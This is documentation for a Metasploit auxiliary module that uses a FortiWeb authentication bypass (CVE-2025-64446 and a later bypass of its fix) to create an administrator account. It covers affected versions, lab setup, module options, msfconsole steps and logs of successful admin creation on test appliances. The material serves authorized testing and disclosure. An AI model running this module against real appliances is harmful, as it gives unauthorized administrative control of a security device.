## Vulnerable Application
This auxiliary module exploits path confusion in the Fortinet FortiWeb management interface to create a local
administrator. It supports the original [CVE-2025-64446](https://www.fortiguard.com/psirt/FG-IR-25-910) bypass and the
[CVE-2026-142383](https://fortiguard.fortinet.com/psirt/FG-IR-26-280) bypass of the original fix.

| Branch | CVE-2025-64446 | CVE-2026-142383 | Release fixing both |
| --- | --- | --- | --- |
| 8.0 | 8.0.0–8.0.1 | 8.0.2–8.0.5 | 8.0.6 |
| 7.6 | 7.6.0–7.6.4 | 7.6.5–7.6.9 | 7.6.10 |
| 7.4 | 7.4.0–7.4.9 | 7.4.10–7.4.13 | 7.4.14 |
| 7.2 | 7.2.0–7.2.11 | 7.2.12 | 7.2.13 |
| 7.0 | 7.0.0–7.0.11 | Not listed as affected | 7.0.12 |

Unsupported 6.x releases can also expose the original bypass. The check compares a normal unauthenticated request
with a path confusion request for protected system information. It makes no configuration changes. A positive result
on an older release, such as 8.0.1, proves the original bypass; it does not establish CVE-2026-142383 on a newer release.
The module reports a license restriction as inconclusive. Running it creates an account that remains on the appliance.

## Testing
The updated module has been exercised against genuine FortiWeb-HyperV 7.6.5 build1080 and 8.0.1 build0047 appliances.
On 7.6.5, the ordinary API request returned 401, the original bypass returned 403, and the new bypass returned protected
system information. Administrator creation, ordinary login with the new credentials, duplicate-name rejection, and
execution with AutoCheck disabled all succeeded. The temporary test accounts were removed through the console or by restoring a pre-test checkpoint.

Download a suitable FortiWeb-VM image from Fortinet and create a new VM. Use an affected release from the second CVE
column to test CVE-2026-142383, and the corresponding fixed release for a negative test. An expired or otherwise invalid
VM license can cause HTTP 423 responses and prevent testing. When creating the VM, assign the first network interface to a
network you can target later (e.g. your external network), optionally, assign the second network interface to a private
network. Power on the VM, and login to the console with the default username `admin` and a blank password. You will be
asked to create a new admin password. Once you are at the CLI, you can assign an IP address to the management
interface (on `port1`) for your (external) network:

```
FortiWeb # config system interface 

FortiWeb (interface) # edit port1 

FortiWeb (port1) # set ip 192.168.86.200 255.255.255.0

FortiWeb (port1) # end

FortiWeb #
```

You should now be able to access the management interface via HTTPS, e.g. `https://192.168.86.200/login`.

## Options

### NEW_USERNAME
Username to use when creating a new admin account (Defaults to a random value).

### NEW_PASSWORD
Password to use when creating a new admin account (Defaults to a random value).

## Advanced Options

The following advanced options do not need to be changed against a target in a default configuration.

### FORTIWEB_ACCESS_PROFILE
The access profile to use for the new admin account (Defaults to `prof_admin`).

### FORTIWEB_DOMAIN
The domain to use for the new admin account (Defaults to `root`).

### FORTIWEB_DEFAULT_ADMIN_ACCOUNT
The default FortiWeb admin account name (Defaults to `admin`).

## Verification Steps

1. Start msfconsole
2. `use auxiliary/admin/http/fortinet_fortiweb_create_admin`

Configure the target:

3. `set RHOST <TARGET_IP_ADDRESS>`
4. `set RPORT <TARGET_HTTP_OR_HTTPS_PORT>` (If different from the default of 443)
5. `set SSL true` (Or set to false if targeting HTTP)

Configure the new admin account you will create. The module will supply a default random value for these.

6. `set NEW_USERNAME <NEW_ADMIN_NAME>`
7. `set NEW_PASSWORD <NEW_ADMIN_PASSWORD>`

Run the module:

8. `check` — expect protected system information and a vulnerable result on an affected, usable appliance.
9. `run verbose=true` — expect the module to verify that the new administrator appears in the CMDB.

Verify you can login using the new admin account you just created:

10. Browse to `https://<TARGET_IP_ADDRESS>:<TARGET_HTTP_OR_HTTPS_PORT>/login` and login using `<NEW_ADMIN_NAME>:<NEW_ADMIN_PASSWORD>`
11. Run the module again with the same username. It should reject the existing account without replacing its password.
12. Remove the test account through the administrative UI or the console (`config system admin`, `delete <NEW_ADMIN_NAME>`, `end`).

## Scenarios

### CVE-2026-142383 on FortiWeb 7.6.5

This run used the genuine FortiWeb-HyperV 7.6.5 build1080 image with `VERBOSE true`. The preflight
ordinary API request returned 401, the original bypass returned 403, and the newer bypass returned 200.
The module created a new administrator, and a separate normal login verified its credentials and access
to the protected system-state API. A second run rejected the existing username. ANSI color sequences
have been removed and the temporary password is redacted. The VM was restored to its pre-test checkpoint,
and a final CMDB read confirmed that the test administrator was absent. The console used `-n`, so database
persistence was not exercised.

```text
[*] Processing /tmp/fortiweb-aux-765-verbose.rc for ERB directives.
resource (/tmp/fortiweb-aux-765-verbose.rc)> use auxiliary/admin/http/fortinet_fortiweb_create_admin
resource (/tmp/fortiweb-aux-765-verbose.rc)> set RHOSTS 192.0.2.3
RHOSTS => 192.0.2.3
resource (/tmp/fortiweb-aux-765-verbose.rc)> set NEW_USERNAME joe_7f0c
NEW_USERNAME => joe_7f0c
resource (/tmp/fortiweb-aux-765-verbose.rc)> set NEW_PASSWORD <redacted>
NEW_PASSWORD => <redacted>
resource (/tmp/fortiweb-aux-765-verbose.rc)> set VERBOSE true
VERBOSE => true
resource (/tmp/fortiweb-aux-765-verbose.rc)> check
[+] 192.0.2.3:443 - The target is vulnerable. Authentication bypass returned protected system information from FortiWeb 7.6.5 (CVE-2026-142383)
resource (/tmp/fortiweb-aux-765-verbose.rc)> run verbose=true
[*] Running module against 192.0.2.3
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. Authentication bypass returned protected system information from FortiWeb 7.6.5 (CVE-2026-142383)
[!] No active DB -- Credential data will not be saved!
[+] New admin account successfully created: joe_7f0c:<redacted>
[+] Login via https://192.0.2.3/login
[*] Auxiliary module execution completed
resource (/tmp/fortiweb-aux-765-verbose.rc)> run verbose=true
[*] Running module against 192.0.2.3
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. Authentication bypass returned protected system information from FortiWeb 7.6.5 (CVE-2026-142383)
[-] Auxiliary aborted due to failure: bad-config: NEW_USERNAME already exists; select a different administrator name
[*] Auxiliary module execution completed
resource (/tmp/fortiweb-aux-765-verbose.rc)> exit -y
```

### Original implementation (Success against FortiWeb 8.0.1)

```
msf > use auxiliary/admin/http/fortinet_fortiweb_create_admin 
msf auxiliary(admin/http/fortinet_fortiweb_create_admin) > set RHOST 192.168.86.202
RHOST => 192.168.86.202
msf auxiliary(admin/http/fortinet_fortiweb_create_admin) > set NEW_USERNAME pwn3d
NEW_USERNAME => pwn3d
msf auxiliary(admin/http/fortinet_fortiweb_create_admin) > set NEW_PASSWORD pwn3d
NEW_PASSWORD => pwn3d
msf auxiliary(admin/http/fortinet_fortiweb_create_admin) > check
[*] 192.168.86.202:443 - The target appears to be vulnerable.
msf auxiliary(admin/http/fortinet_fortiweb_create_admin) > run
[*] Running module against 192.168.86.202
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target appears to be vulnerable.
[+] New admin account successfully created: pwn3d:pwn3d
[+] Login via https://192.168.86.202:443/login
[*] Auxiliary module execution completed
```
